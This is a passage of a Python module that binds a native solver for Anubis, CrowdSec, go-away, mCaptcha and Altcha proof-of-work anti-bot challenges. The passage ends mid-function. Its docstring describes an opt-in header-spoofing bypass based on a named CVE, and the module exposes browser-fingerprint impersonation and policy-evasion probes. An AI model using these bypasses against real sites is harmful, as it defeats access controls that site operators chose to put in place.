"""
anubis_solver — solve TecharoHQ/anubis proof-of-work challenges from Python.

The asymmetry worth noticing: generating an image spends somebody's style,
generating a nonce spends a few watt-seconds. Only one of those is in this
library, and the discourse is never about that one.

The heavy lifting (SHA-256 in a tight loop, multi-threaded nonce search) happens
in ``anubis_solver.c``, which is compiled to a shared object and loaded through
ctypes. This module is the Python face of that library:

    from anubis_solver import AnubisClient

    client = AnubisClient("http://127.0.0.1:8923")
    resp = client.get("/")          # solves the challenge automatically
    print(resp.status_code, resp.text)

Supported challenge algorithms
------------------------------
``fast`` / ``slow`` (JavaScript, SHA-256 over ``challenge || str(nonce)`` with
``difficulty`` leading zero *nibbles*), ``sha256`` (WebAssembly, SHA-256 over
``raw_challenge_bytes || uint32_nonce``), ``argon2id`` (Argon2id with the
challenge as password and the nonce as salt) and ``hashx`` (Tor's HashX
interpreter).  The four WebAssembly algorithms take ``difficulty`` in leading
zero *bits*.

CVE-2026-62314 (Anubis v1.22.0 .. < v1.26.0-pre1) can be used as an opt-in fast
path: when a challenge is returned, the client may retry with a spoofed
``X-Original-URI`` header that matches the shipped ``keep-internet-working``
ALLOW rules, skipping the proof-of-work entirely. That is an *exploit of a
known access-control vulnerability*, not the documented protocol, so it is
**disabled by default** and further restricted to loopback/private targets
unless ``allow_remote_cve=True`` is passed. Use it only against systems you are
authorized to test.

The library is intentionally read-only with respect to the Anubis server: it
performs the same GET/POST flow a browser does, using whatever cookies the
server sets.
"""

from __future__ import annotations

import base64
import ctypes
import hashlib
import http.client
import ipaddress
import json
import os
import re
import socket
import ssl
import subprocess
import sys
import threading
import time
import warnings
from html import unescape
from dataclasses import asdict, dataclass, field
from pathlib import Path
from typing import Any
from urllib.parse import quote, urljoin, urlsplit

import requests

try:  # optional: browser TLS/HTTP2 fingerprint impersonation
    from curl_cffi.requests import Session as CurlCffiSession
    from curl_cffi.requests.exceptions import RequestException as CurlCffiError

    HAVE_CURL_CFFI = True
except ImportError:  # pragma: no cover - depends on the environment
    CurlCffiSession = None  # type: ignore[assignment]
    CurlCffiError = None  # type: ignore[assignment]
    HAVE_CURL_CFFI = False

REQUEST_ERRORS: tuple[type[BaseException], ...] = (
    (requests.RequestException, CurlCffiError)
    if CurlCffiError is not None
    else (requests.RequestException,)
)

__version__ = "2.120"
__all__ = [
    "AnubisClient",
    "make_session",
    "HAVE_CURL_CFFI",
    "AnubisSolver",
    "AnubisChallenge",
    "Solution",
    "ChallengeError",
    "SolverError",
    "UnsupportedAlgorithm",
    "parse_challenge",
    "decode_jwt_payload",
    "TransferDowngradeResult",
    "ProbeResult",
    "CrowdSecChallenge",
    "CrowdSecSolution",
    "CrowdSecClient",
    "parse_crowdsec_challenge",
    "crowdsec_fingerprint",
    "mikudom_fingerprint",
    "MIKUDOM_PROFILES",
    "MIKUDOM_DEFAULT_PROFILE",
    "GoAwayChallenge",
    "GoAwaySolution",
    "GoAwayClient",
    "MCaptchaChallenge",
    "MCaptchaSolution",
    "MCaptchaClient",
    "MCAPTCHA_CONFIG_PATH",
    "MCAPTCHA_VERIFY_PATH",
    "MCAPTCHA_TOKEN_FIELD",
    "AltchaChallenge",
    "AltchaSolution",
    "ALTCHA_CHALLENGE_PATH",
]

# ---------------------------------------------------------------------------
# ctypes contract with anubis_solver.c
# ---------------------------------------------------------------------------

ANUBIS_OK = 0
ANUBIS_ERR_ARG = 1
ANUBIS_ERR_UNSOLVED = 2
ANUBIS_ERR_INTERNAL = 3
ANUBIS_ERR_UNSUPPORTED = 4
ANUBIS_ERR_TIMEOUT = 5

# Backend bits, mirroring ANUBIS_BACKEND_* in include/anubis-solver.h.
# Provider bits, mirroring ANUBIS_PROVIDER_* in include/anubis-solver.h.
ANUBIS_PROVIDER_UNKNOWN = 0
ANUBIS_PROVIDER_ANUBIS = 0x01
ANUBIS_PROVIDER_CROWDSEC = 0x02
ANUBIS_PROVIDER_GOAWAY = 0x04

BACKEND_BITS = (0x01, 0x02, 0x04, 0x08, 0x10, 0x20, 0x40, 0x80)
BACKEND_ORDER = ("cpu", "cuda", "i915", "levelzero", "vulkan", "opencl", "tpu", "ptx")

_RC_TEXT = {
    ANUBIS_ERR_ARG: "invalid argument",
    ANUBIS_ERR_UNSOLVED: "no solution found",
    ANUBIS_ERR_INTERNAL: "internal error (thread/allocation failure)",
    ANUBIS_ERR_UNSUPPORTED: "not supported by this build",
    ANUBIS_ERR_TIMEOUT: "timed out",
}

_HERE = Path(__file__).resolve().parent
_LIB_NAMES = ("libanubis_solver.so", "libanubis_solver.dylib", "anubis_solver.dll")


class SolverError(RuntimeError):
    """Raised when the native solver fails for a reason other than 'not found'."""


class ChallengeError(RuntimeError):
    """Raised when a challenge page cannot be parsed or is malformed."""


class UnsupportedAlgorithm(ChallengeError):
    """Raised for challenge algorithms this library does not implement."""


@dataclass
class AnubisChallenge:
    """A parsed Anubis challenge page payload."""

    id: str
    random_data: str
    algorithm: str
    difficulty: int
    method: str = ""
    extensions: list[str] = field(default_factory=list)
    policy_rule_hash: str = ""
    raw: dict = field(default_factory=dict)

    @staticmethod
    def _extract_extensions(payload: dict, chall: Any, rules: dict) -> list[str]:
        """Read the challenge extensions from either payload spelling."""
        sources: list[Any] = [chall, rules, payload]
        for source in sources:
            if not isinstance(source, dict):
                continue
            ext = source.get("extensions")
            if isinstance(ext, list):
                return [str(v) for v in ext if isinstance(v, (str, int, float))]
        return []

    @staticmethod
    def _extract_policy_rule_hash(payload: dict, chall: Any, rules: dict) -> str:
        for source in (chall, rules, payload):
            if isinstance(source, dict):
                for key in ("policyRuleHash", "policy_rule_hash", "policyRule"):
                    value = source.get(key)
                    if isinstance(value, str) and value:
                        return value
        return ""

    @classmethod
    def from_payload(cls, payload: dict) -> AnubisChallenge:
        try:
            chall = payload["challenge"]
            rules = payload.get("rules") or {}
            if not isinstance(rules, dict):
                raise TypeError("rules is not an object")
        except (KeyError, TypeError) as exc:
            raise ChallengeError(f"malformed anubis challenge payload: {exc}") from exc

        try:
            if isinstance(chall, str):
                # v1.17 .. v1.21: {"challenge": "<hex>", "rules": {...}}.
                # The challenge is deterministic per client, so there is no id.
                return cls(
                    id="",
                    random_data=chall,
                    algorithm=rules.get("algorithm") or "fast",
                    difficulty=int(rules.get("difficulty") or 0),
                    method=rules.get("algorithm") or "",
                    extensions=cls._extract_extensions(payload, chall, rules),
                    policy_rule_hash=cls._extract_policy_rule_hash(
                        payload, chall, rules
                    ),
                    raw=payload,
                )
            # v1.22+: {"challenge": {"id": ..., "randomData": ...}, "rules": ...}
            return cls(
                id=chall["id"],
                random_data=chall["randomData"],
                algorithm=rules["algorithm"],
                difficulty=int(rules["difficulty"]),
                method=chall.get("method", ""),
                extensions=cls._extract_extensions(payload, chall, rules),
                policy_rule_hash=cls._extract_policy_rule_hash(payload, chall, rules),
                raw=payload,
            )
        except (KeyError, TypeError, ValueError) as exc:
            raise ChallengeError(f"malformed anubis challenge payload: {exc}") from exc


@dataclass
class Solution:
    """Result of solving one challenge."""

    nonce: int
    response: str
    elapsed_ms: float
    algorithm: str
    difficulty: int
    wait_ms: float = 0.0

    @property
    def response_hex(self) -> str:
        return self.response


def decode_jwt_payload(token: str) -> dict:
    """Decode a JWT payload without verifying its signature.

    Anubis's clearance cookie is an HS256 JWT. Reading its ``policyRule``,
    ``method``, ``action`` and ``challenge`` claims is useful when checking
    which rule a clearance was actually issued for. This deliberately does
    not verify the signature and must not be used for authentication.
    """
    raw = str(token).strip()
    if raw.startswith("Bearer "):
        raw = raw[7:].strip()
    parts = raw.split(".")
    if len(parts) < 2:
        raise ValueError("not a JWT")
    body = parts[1]
    body += "=" * (-len(body) % 4)
    try:
        data = base64.urlsafe_b64decode(body.encode("ascii"))
        payload = json.loads(data.decode("utf-8"))
    except (ValueError, UnicodeDecodeError) as exc:
        raise ValueError(f"malformed JWT payload: {exc}") from exc
    if not isinstance(payload, dict):
        raise ValueError("JWT payload is not an object")
    return payload


@dataclass
class TransferDowngradeResult:
    """Outcome of an opt-in cross-policy challenge transfer attempt."""

    accepted: bool
    target: str
    source: str
    issued_algorithm: str = ""
    issued_difficulty: int = 0
    issued_extensions: list[str] = field(default_factory=list)
    status: int = 0
    policy_rule: str = ""
    method: str = ""
    action: str = ""
    waited_ms: float = 0.0
    detail: str = ""

    def to_dict(self) -> dict:
        return asdict(self)


@dataclass
class ProbeResult:
    """Outcome of one opt-in policy-evasion probe."""

    name: str
    url: str
    status: int = 0
    challenged: bool = False
    allowed: bool = False
    headers: dict = field(default_factory=dict)
    body: str = ""
    details: dict = field(default_factory=dict)

    def to_dict(self) -> dict:
        return asdict(self)


# ---------------------------------------------------------------------------
# Native library discovery / build
# ---------------------------------------------------------------------------


def _candidate_paths() -> list[Path]:
    paths: list[Path] = []
    env = os.environ.get("ANUBIS_SOLVER_LIB")
    if env:
        paths.append(Path(env))
    for name in _LIB_NAMES:
        paths.append(_HERE / name)
        # the wheel keeps the object in a package so it survives installation
        paths.append(_HERE / "_anubis_solver_native" / name)
    return paths


_CDLL_CACHE: dict[str, ctypes.CDLL] = {}
_CDLL_LOCK = threading.Lock()
_BUILD_ATTEMPTED = False


def _open_cdll(path: str | os.PathLike) -> ctypes.CDLL:
    key = str(Path(path).resolve())
    with _CDLL_LOCK:
        lib = _CDLL_CACHE.get(key)
        if lib is not None:
            return lib
        lib = ctypes.CDLL(str(path))
        _CDLL_CACHE[key] = lib
        return lib


def _build_library() -> Path | None:
    """Build the shared object with make (C compiler + x86-64 assembler)."""
    global _BUILD_ATTEMPTED
    with _CDLL_LOCK:
        if _BUILD_ATTEMPTED:
            return None
        _BUILD_ATTEMPTED = True
    if not (_HERE / "Makefile").exists():
        return None
    out = _HERE / "libanubis_solver.so"
    try:
        proc = subprocess.run(
            ["make", "-C", str(_HERE), "-s"],
            capture_output=True,
            text=True,
            timeout=180,
        )
    except (OSError, subprocess.SubprocessError):
        return None
    if proc.returncode != 0 or not out.exists():
        return None
    return out


def load_library(path: str | os.PathLike | None = None) -> ctypes.CDLL:
    if path is not None:
        return _open_cdll(path)

    for candidate in _candidate_paths():
        if candidate.exists():
            return _open_cdll(candidate)

    built = _build_library()
    if built is not None:
        return _open_cdll(built)

    raise SolverError(
        "could not find or build libanubis_solver.so; run `make` in "
        f"{_HERE} or set ANUBIS_SOLVER_LIB"
    )


class _Native:
    """Thin typed wrapper around the C functions."""

    def __init__(self, path: str | os.PathLike | None = None) -> None:
        self.lib = load_library(path)
        lib = self.lib

        lib.anubis_solver_version.restype = ctypes.c_char_p
        lib.anubis_solver_version.argtypes = []

        # Added in 2.0.2; a prebuilt .so from an older release may lack it.
        try:
            lib.easter.restype = ctypes.c_char_p
            lib.easter.argtypes = []
            self._has_easter = True
        except AttributeError:
            self._has_easter = False

        # Backend inventory, also 2.0.2. A .so from before it answers an empty
        # list, which the caller can tell apart from "cpu only" by the mask.
        self._has_backends = hasattr(lib, "anubis_backends_compiled")
        if self._has_backends:
            lib.anubis_backends_compiled.restype = ctypes.c_int
            lib.anubis_backends_compiled.argtypes = []
            lib.anubis_backends_available.restype = ctypes.c_int
            lib.anubis_backends_available.argtypes = []
            lib.anubis_backend_name.restype = ctypes.c_char_p
            lib.anubis_backend_name.argtypes = [ctypes.c_int]

        lib.anubis_gpu_info.restype = ctypes.c_char_p
        lib.anubis_gpu_info.argtypes = []

        lib.anubis_default_threads.restype = ctypes.c_int
        lib.anubis_default_threads.argtypes = []

        lib.anubis_cpu_affinity_info.restype = ctypes.c_char_p
        lib.anubis_cpu_affinity_info.argtypes = []

        lib.anubis_batch_width.restype = ctypes.c_int
        lib.anubis_batch_width.argtypes = []

        lib.anubis_sha256_hex.restype = ctypes.c_int
        lib.anubis_sha256_hex.argtypes = [
            ctypes.c_char_p,
            ctypes.c_size_t,
            ctypes.c_char_p,
        ]

        lib.anubis_solve_nibbles.restype = ctypes.c_int
        lib.anubis_solve_nibbles.argtypes = [
            ctypes.c_char_p,
            ctypes.c_int,
            ctypes.c_int,
            ctypes.c_int64,
            ctypes.c_double,
            ctypes.POINTER(ctypes.c_uint64),
            ctypes.c_char_p,
            ctypes.POINTER(ctypes.c_double),
        ]

        lib.anubis_verify_nibbles.restype = ctypes.c_int
        lib.anubis_verify_nibbles.argtypes = [
            ctypes.c_char_p,
            ctypes.c_uint64,
            ctypes.c_int,
            ctypes.c_char_p,
        ]

        lib.anubis_solve_bits.restype = ctypes.c_int
        lib.anubis_solve_bits.argtypes = [
            ctypes.c_char_p,
            ctypes.c_int,
            ctypes.c_int,
            ctypes.c_double,
            ctypes.POINTER(ctypes.c_uint32),
            ctypes.c_char_p,
            ctypes.POINTER(ctypes.c_double),
        ]

        lib.anubis_verify_bits.restype = ctypes.c_int
        lib.anubis_verify_bits.argtypes = [
            ctypes.c_char_p,
            ctypes.c_uint32,
            ctypes.c_int,
            ctypes.c_char_p,
        ]

        for name in ("anubis_solve_argon2id", "anubis_solve_hashx",
                     "anubis_solve_meatrider"):
            fn = getattr(lib, name)
            fn.restype = ctypes.c_int
            fn.argtypes = [
                ctypes.c_char_p,
                ctypes.c_int,
                ctypes.c_int,
                ctypes.c_double,
                ctypes.POINTER(ctypes.c_uint32),
                ctypes.c_char_p,
                ctypes.POINTER(ctypes.c_double),
            ]

        if hasattr(lib, "anubis_solve_tensor"):
            fn = lib.anubis_solve_tensor
            fn.restype = ctypes.c_int
            fn.argtypes = [
                ctypes.c_char_p,
                ctypes.c_int,
                ctypes.c_int,
                ctypes.c_double,
                ctypes.POINTER(ctypes.c_uint32),
                ctypes.c_char_p,
                ctypes.POINTER(ctypes.c_double),
            ]

        # TPU entry points (2.0.3). Optional: an older .so lacks them.
        self._has_tpu = hasattr(lib, "anubis_tpu_solve")
        if self._has_tpu:
            lib.anubis_tpu_available.restype = ctypes.c_int
            lib.anubis_tpu_available.argtypes = []
            lib.anubis_tpu_info.restype = ctypes.c_char_p
            lib.anubis_tpu_info.argtypes = []
            lib.anubis_tpu_solve.restype = ctypes.c_int
            lib.anubis_tpu_solve.argtypes = [
                ctypes.c_char_p,
                ctypes.c_uint32,
                ctypes.c_int,
                ctypes.c_int,
                ctypes.c_uint64,
                ctypes.c_double,
                ctypes.POINTER(ctypes.c_uint32),
                ctypes.c_char_p,
                ctypes.POINTER(ctypes.c_double),
            ]
        for name in ("anubis_verify_argon2id", "anubis_verify_hashx",
                     "anubis_verify_meatrider", "anubis_verify_tensor"):
            fn = getattr(lib, name)
            fn.restype = ctypes.c_int
            fn.argtypes = [
                ctypes.c_char_p,
                ctypes.c_uint32,
                ctypes.c_int,
                ctypes.c_char_p,
            ]

        # meatrider introspection: the header, nBits, and what the work is
        # worth. Optional, so an older .so still loads.
        self._has_meatrider_info = hasattr(lib, "anubis_meatrider_header")
        if self._has_meatrider_info:
            lib.anubis_meatrider_header.restype = ctypes.c_int
            lib.anubis_meatrider_header.argtypes = [
                ctypes.c_char_p, ctypes.c_int, ctypes.c_uint32, ctypes.c_char_p,
            ]
            lib.anubis_meatrider_bits.restype = ctypes.c_uint
            lib.anubis_meatrider_bits.argtypes = [ctypes.c_int]
            for name in ("anubis_meatrider_price_usd", "anubis_meatrider_asic_seconds"):
                fn = getattr(lib, name)
                fn.restype = ctypes.c_double
                fn.argtypes = [ctypes.c_int, ctypes.c_double]
            lib.anubis_meatrider_tier.restype = ctypes.c_char_p
            lib.anubis_meatrider_tier.argtypes = [ctypes.c_int]
            lib.anubis_meatrider_difficulty_for_usd.restype = ctypes.c_int
            lib.anubis_meatrider_difficulty_for_usd.argtypes = [
                ctypes.c_double, ctypes.c_double,
            ]

        # CrowdSec AppSec challenge. Optional: an older .so lacks it.
        self._has_crowdsec = hasattr(lib, "anubis_crowdsec_pow")
        if self._has_crowdsec:
            lib.anubis_crowdsec_js_available.restype = ctypes.c_int
            lib.anubis_crowdsec_js_available.argtypes = []
            lib.anubis_crowdsec_pow.restype = ctypes.c_int
            lib.anubis_crowdsec_pow.argtypes = [
                ctypes.c_char_p, ctypes.c_int, ctypes.c_int, ctypes.c_double,
                ctypes.c_char_p, ctypes.c_size_t, ctypes.c_char_p,
                ctypes.POINTER(ctypes.c_double),
            ]
            lib.anubis_crowdsec_verify.restype = ctypes.c_int
            lib.anubis_crowdsec_verify.argtypes = [
                ctypes.c_char_p, ctypes.c_char_p, ctypes.c_int,
            ]
            lib.anubis_crowdsec_key.restype = ctypes.c_int
            lib.anubis_crowdsec_key.argtypes = [
                ctypes.c_char_p, ctypes.c_char_p, ctypes.c_size_t,
                ctypes.POINTER(ctypes.c_int), ctypes.c_double,
                ctypes.c_char_p, ctypes.c_size_t,
            ]
            lib.anubis_crowdsec_submit.restype = ctypes.c_int
            lib.anubis_crowdsec_submit.argtypes = [
                ctypes.c_char_p, ctypes.c_char_p, ctypes.c_char_p,
                ctypes.c_char_p, ctypes.c_char_p, ctypes.c_char_p,
                ctypes.c_size_t, ctypes.c_char_p, ctypes.c_size_t,
            ]

        # Provider detection (2.60). Optional: older .so lacks it.
        self._has_detect = hasattr(lib, "anubis_detect_provider")
        if self._has_detect:
            lib.anubis_detect_provider.restype = ctypes.c_int
            lib.anubis_detect_provider.argtypes = [ctypes.c_char_p, ctypes.c_size_t]
            lib.anubis_provider_name.restype = ctypes.c_char_p
            lib.anubis_provider_name.argtypes = [ctypes.c_int]

        # go-away js-pow-sha256. Optional: an older .so lacks it.
        self._has_goaway = hasattr(lib, "anubis_goaway_pow")
        if self._has_goaway:
            lib.anubis_goaway_pow.restype = ctypes.c_int
            lib.anubis_goaway_pow.argtypes = [
                ctypes.c_char_p, ctypes.c_int, ctypes.c_int, ctypes.c_double,
                ctypes.c_char_p, ctypes.c_size_t,
                ctypes.POINTER(ctypes.c_double),
            ]
            lib.anubis_goaway_verify.restype = ctypes.c_int
            lib.anubis_goaway_verify.argtypes = [
                ctypes.c_char_p, ctypes.c_char_p, ctypes.c_int,
            ]

        # mCaptcha SHA-256 PoW. Optional: an older .so lacks it.
        self._has_mcaptcha = hasattr(lib, "anubis_mcaptcha_pow")
        if self._has_mcaptcha:
            lib.anubis_mcaptcha_pow.restype = ctypes.c_int
            lib.anubis_mcaptcha_pow.argtypes = [
                ctypes.c_char_p, ctypes.c_char_p, ctypes.c_uint32,
                ctypes.c_int, ctypes.c_double,
                ctypes.POINTER(ctypes.c_uint64), ctypes.c_char_p,
                ctypes.c_size_t, ctypes.POINTER(ctypes.c_double),
            ]
            lib.anubis_mcaptcha_verify.restype = ctypes.c_int
            lib.anubis_mcaptcha_verify.argtypes = [
                ctypes.c_char_p, ctypes.c_char_p, ctypes.c_uint64,
                ctypes.c_char_p, ctypes.c_uint32,
            ]

        # Altcha PoW. Optional: an older .so lacks it, and the SHA-384/512
        # entry points only exist in builds from the multi-algorithm port.
        self._has_altcha = hasattr(lib, "anubis_altcha_solve")
        self._has_altcha_alg = hasattr(lib, "anubis_altcha_solve_alg")
        self._has_altcha_kdf = hasattr(lib, "anubis_altcha_solve_kdf")
        if self._has_altcha:
            lib.anubis_altcha_solve.restype = ctypes.c_int
            lib.anubis_altcha_solve.argtypes = [
                ctypes.c_char_p, ctypes.c_char_p, ctypes.c_uint32,
                ctypes.c_uint32, ctypes.c_char_p, ctypes.c_int,
                ctypes.c_int, ctypes.c_double,
                ctypes.POINTER(ctypes.c_uint64), ctypes.c_char_p,
                ctypes.c_size_t, ctypes.POINTER(ctypes.c_double),
            ]
            lib.anubis_altcha_derive.restype = ctypes.c_int
            lib.anubis_altcha_derive.argtypes = [
                ctypes.c_char_p, ctypes.c_char_p, ctypes.c_uint32,
                ctypes.c_uint32, ctypes.c_int, ctypes.c_uint64,
                ctypes.c_char_p, ctypes.c_size_t,
            ]
            lib.anubis_altcha_verify.restype = ctypes.c_int
            lib.anubis_altcha_verify.argtypes = [
                ctypes.c_char_p, ctypes.c_char_p, ctypes.c_uint32,
                ctypes.c_uint32, ctypes.c_char_p, ctypes.c_int,
                ctypes.c_uint64, ctypes.c_char_p,
            ]
            if self._has_altcha_alg:
                lib.anubis_altcha_solve_alg.restype = ctypes.c_int
                lib.anubis_altcha_solve_alg.argtypes = [
                    ctypes.c_char_p, ctypes.c_char_p, ctypes.c_uint32,
                    ctypes.c_uint32, ctypes.c_char_p, ctypes.c_int,
                    ctypes.c_int, ctypes.c_int, ctypes.c_double,
                    ctypes.POINTER(ctypes.c_uint64), ctypes.c_char_p,
                    ctypes.c_size_t, ctypes.POINTER(ctypes.c_double),
                ]
                lib.anubis_altcha_derive_alg.restype = ctypes.c_int
                lib.anubis_altcha_derive_alg.argtypes = [
                    ctypes.c_char_p, ctypes.c_char_p, ctypes.c_uint32,
                    ctypes.c_uint32, ctypes.c_int, ctypes.c_int,
                    ctypes.c_uint64, ctypes.c_char_p, ctypes.c_size_t,
                ]
                lib.anubis_altcha_verify_alg.restype = ctypes.c_int
                lib.anubis_altcha_verify_alg.argtypes = [
                    ctypes.c_char_p, ctypes.c_char_p, ctypes.c_uint32,
                    ctypes.c_uint32, ctypes.c_char_p, ctypes.c_int,
                    ctypes.c_int, ctypes.c_uint64, ctypes.c_char_p,
                ]
            if self._has_altcha_kdf:
                lib.anubis_altcha_solve_kdf.restype = ctypes.c_int
                lib.anubis_altcha_solve_kdf.argtypes = [
                    ctypes.c_char_p, ctypes.c_char_p, ctypes.c_uint32,
                    ctypes.c_uint32, ctypes.c_char_p, ctypes.c_int,
                    ctypes.c_int, ctypes.c_int, ctypes.c_int,
                    ctypes.c_double, ctypes.POINTER(ctypes.c_uint64),
                    ctypes.c_char_p, ctypes.c_size_t,
                    ctypes.POINTER(ctypes.c_double),
                ]
                lib.anubis_altcha_derive_kdf.restype = ctypes.c_int
                lib.anubis_altcha_derive_kdf.argtypes = [
                    ctypes.c_char_p, ctypes.c_char_p, ctypes.c_uint32,
                    ctypes.c_uint32, ctypes.c_int, ctypes.c_int,
                    ctypes.c_int, ctypes.c_uint64, ctypes.c_char_p,
                    ctypes.c_size_t,
                ]
                lib.anubis_altcha_verify_kdf.restype = ctypes.c_int
                lib.anubis_altcha_verify_kdf.argtypes = [
                    ctypes.c_char_p, ctypes.c_char_p, ctypes.c_uint32,
                    ctypes.c_uint32, ctypes.c_char_p, ctypes.c_int,
                    ctypes.c_int, ctypes.c_int, ctypes.c_uint64,
                    ctypes.c_char_p,
                ]

        # MikuDOM: the fpscanner environment model. Optional.
        self._has_mikudom = hasattr(lib, "anubis_mikudom_fingerprint")
        if self._has_mikudom:
            lib.anubis_mikudom_fingerprint.restype = ctypes.c_int
            lib.anubis_mikudom_fingerprint.argtypes = [
                ctypes.c_char_p, ctypes.c_char_p, ctypes.c_char_p,
                ctypes.c_char_p, ctypes.c_size_t, ctypes.c_char_p,
                ctypes.c_size_t,
            ]
            lib.anubis_mikudom_profiles.restype = ctypes.c_char_p
            lib.anubis_mikudom_profiles.argtypes = []

    # -- provider detection ----------------------------------------------
    def detect_provider_mask(self, body: str | bytes) -> int:
        if not self._has_detect:
            return 0
        data = body.encode() if isinstance(body, str) else body
        return int(self.lib.anubis_detect_provider(data, len(data)))

    def provider_name(self, mask: int) -> str:
        if not self._has_detect:
            return "unknown"
        name = self.lib.anubis_provider_name(int(mask))
        return name.decode() if name else "unknown"

    def goaway_pow(self, challenge_hex: str, difficulty: int, threads: int = 0,
                   budget_ms: float = 0.0) -> tuple[str, float]:
        if not self._has_goaway:
            raise SolverError("this libanubis_solver.so has no go-away support")
        challenge_len = len(challenge_hex)
        token = ctypes.create_string_buffer(challenge_len + 32)
        elapsed = ctypes.c_double(0.0)
        rc = self.lib.anubis_goaway_pow(
            challenge_hex.encode(), int(difficulty), int(threads),
            float(budget_ms), token, len(token), ctypes.byref(elapsed),
        )
        if rc != ANUBIS_OK:
            raise SolverError(f"go-away pow failed: {_RC_TEXT.get(rc, rc)}")
        return token.value.decode(), float(elapsed.value)

    def goaway_verify(self, challenge_hex: str, token_hex: str, difficulty: int) -> bool:
        if not self._has_goaway:
            raise SolverError("this libanubis_solver.so has no go-away support")
        rc = self.lib.anubis_goaway_verify(
            challenge_hex.encode(), token_hex.encode(), int(difficulty)
        )
        if rc not in (ANUBIS_OK, ANUBIS_ERR_UNSOLVED):
            raise SolverError(f"go-away verify failed: {_RC_TEXT.get(rc, rc)}")
        return rc == ANUBIS_OK

    # -- mCaptcha SHA-256 PoW --------------------------------------------
    def mcaptcha_pow(self, salt: str, string: str, difficulty_factor: int,
                     threads: int = 0,
                     budget_ms: float = 0.0) -> tuple[int, str, float]:
        """sha256(salt||u64_le(len)||string||decimal(nonce)) >= target."""
        if not self._has_mcaptcha:
            raise SolverError("this libanubis_solver.so has no mCaptcha support")
        nonce = ctypes.c_uint64(0)
        result = ctypes.create_string_buffer(40)
        elapsed = ctypes.c_double(0.0)
        rc = self.lib.anubis_mcaptcha_pow(
            salt.encode(), string.encode(), int(difficulty_factor),
            int(threads), float(budget_ms), ctypes.byref(nonce),
            result, len(result), ctypes.byref(elapsed),
        )
        if rc != ANUBIS_OK:
            raise SolverError(f"mCaptcha pow failed: {_RC_TEXT.get(rc, rc)}")
        return int(nonce.value), result.value.decode(), float(elapsed.value)

    def mcaptcha_verify(self, salt: str, string: str, nonce: int, result: str,
                        difficulty_factor: int) -> bool:
        if not self._has_mcaptcha:
            raise SolverError("this libanubis_solver.so has no mCaptcha support")
        rc = self.lib.anubis_mcaptcha_verify(
            salt.encode(), string.encode(), int(nonce), str(result).encode(),
            int(difficulty_factor),
        )
        if rc not in (ANUBIS_OK, ANUBIS_ERR_UNSOLVED):
            raise SolverError(f"mCaptcha verify failed: {_RC_TEXT.get(rc, rc)}")
        return rc == ANUBIS_OK

    # -- Altcha PoW ------------------------------------------------------
    def _altcha_alg_ok(self, algorithm: int, kdf: int = 0) -> bool:
        if kdf != 0 and not self._has_altcha_kdf:
            raise SolverError(
                "this libanubis_solver.so has no Altcha PBKDF2; rebuild"
            )
        if self._has_altcha_alg:
            return True
        if algorithm == 256 and kdf == 0:
            return True
        raise SolverError(
            "this libanubis_solver.so only has Altcha SHA-256; rebuild for "
            "SHA-384/512"
        )

    def altcha_solve(self, nonce_hex: str, salt_hex: str, cost: int,
                     key_length: int, key_prefix: str,
                     string_counter: bool = False, threads: int = 0,
                     budget_ms: float = 0.0,
                     algorithm: int = 256, kdf: int = 0) -> tuple[int, str, float]:
        """Derive the key for a candidate counter and search for the prefix."""
        if not self._has_altcha:
            raise SolverError("this libanubis_solver.so has no Altcha support")
        self._altcha_alg_ok(algorithm, kdf)
        counter = ctypes.c_uint64(0)
        key = ctypes.create_string_buffer(129)
        elapsed = ctypes.c_double(0.0)
        if self._has_altcha_kdf and kdf != 0:
            rc = self.lib.anubis_altcha_solve_kdf(
                nonce_hex.encode(), salt_hex.encode(), int(cost),
                int(key_length), key_prefix.encode(),
                1 if string_counter else 0, int(algorithm), int(kdf),
                int(threads), float(budget_ms), ctypes.byref(counter), key,
                len(key), ctypes.byref(elapsed),
            )
        elif self._has_altcha_kdf:
            rc = self.lib.anubis_altcha_solve_kdf(
                nonce_hex.encode(), salt_hex.encode(), int(cost),
                int(key_length), key_prefix.encode(),
                1 if string_counter else 0, int(algorithm), 0, int(threads),
                float(budget_ms), ctypes.byref(counter), key, len(key),
                ctypes.byref(elapsed),
            )
        elif self._has_altcha_alg:
            rc = self.lib.anubis_altcha_solve_alg(
                nonce_hex.encode(), salt_hex.encode(), int(cost),
                int(key_length), key_prefix.encode(),
                1 if string_counter else 0, int(algorithm), int(threads),
                float(budget_ms), ctypes.byref(counter), key, len(key),
                ctypes.byref(elapsed),
            )
        else:
            rc = self.lib.anubis_altcha_solve(
                nonce_hex.encode(), salt_hex.encode(), int(cost),
                int(key_length), key_prefix.encode(),
                1 if string_counter else 0, int(threads), float(budget_ms),
                ctypes.byref(counter), key, len(key), ctypes.byref(elapsed),
            )
        if rc != ANUBIS_OK:
            raise SolverError(f"Altcha pow failed: {_RC_TEXT.get(rc, rc)}")
        return int(counter.value), key.value.decode(), float(elapsed.value)

    def altcha_derive(self, nonce_hex: str, salt_hex: str, cost: int,
                      key_length: int, counter: int,
                      string_counter: bool = False,
                      algorithm: int = 256, kdf: int = 0) -> str:
        """One counter's derived key, as lowercase hex, without searching."""
        if not self._has_altcha:
            raise SolverError("this libanubis_solver.so has no Altcha support")
        self._altcha_alg_ok(algorithm, kdf)
        key = ctypes.create_string_buffer(129)
        if self._has_altcha_kdf:
            rc = self.lib.anubis_altcha_derive_kdf(
                nonce_hex.encode(), salt_hex.encode(), int(cost),
                int(key_length), 1 if string_counter else 0, int(algorithm),
                int(kdf), int(counter), key, len(key),
            )
        elif self._has_altcha_alg:
            rc = self.lib.anubis_altcha_derive_alg(
                nonce_hex.encode(), salt_hex.encode(), int(cost),
                int(key_length), 1 if string_counter else 0, int(algorithm),
                int(counter), key, len(key),
            )
        else:
            rc = self.lib.anubis_altcha_derive(
                nonce_hex.encode(), salt_hex.encode(), int(cost),
                int(key_length), 1 if string_counter else 0, int(counter),
                key, len(key),
            )
        if rc != ANUBIS_OK:
            raise SolverError(f"Altcha derive failed: {_RC_TEXT.get(rc, rc)}")
        return key.value.decode()

    def altcha_verify(self, nonce_hex: str, salt_hex: str, cost: int,
                      key_length: int, key_prefix: str, counter: int,
                      key_hex: str | None = None,
                      string_counter: bool = False,
                      algorithm: int = 256, kdf: int = 0) -> bool:
        if not self._has_altcha:
            raise SolverError("this libanubis_solver.so has no Altcha support")
        self._altcha_alg_ok(algorithm, kdf)
        args = (nonce_hex.encode(), salt_hex.encode(), int(cost),
                int(key_length), key_prefix.encode(),
                1 if string_counter else 0)
        tail = (int(counter),
                None if key_hex is None else str(key_hex).encode())
        if self._has_altcha_kdf:
            rc = self.lib.anubis_altcha_verify_kdf(
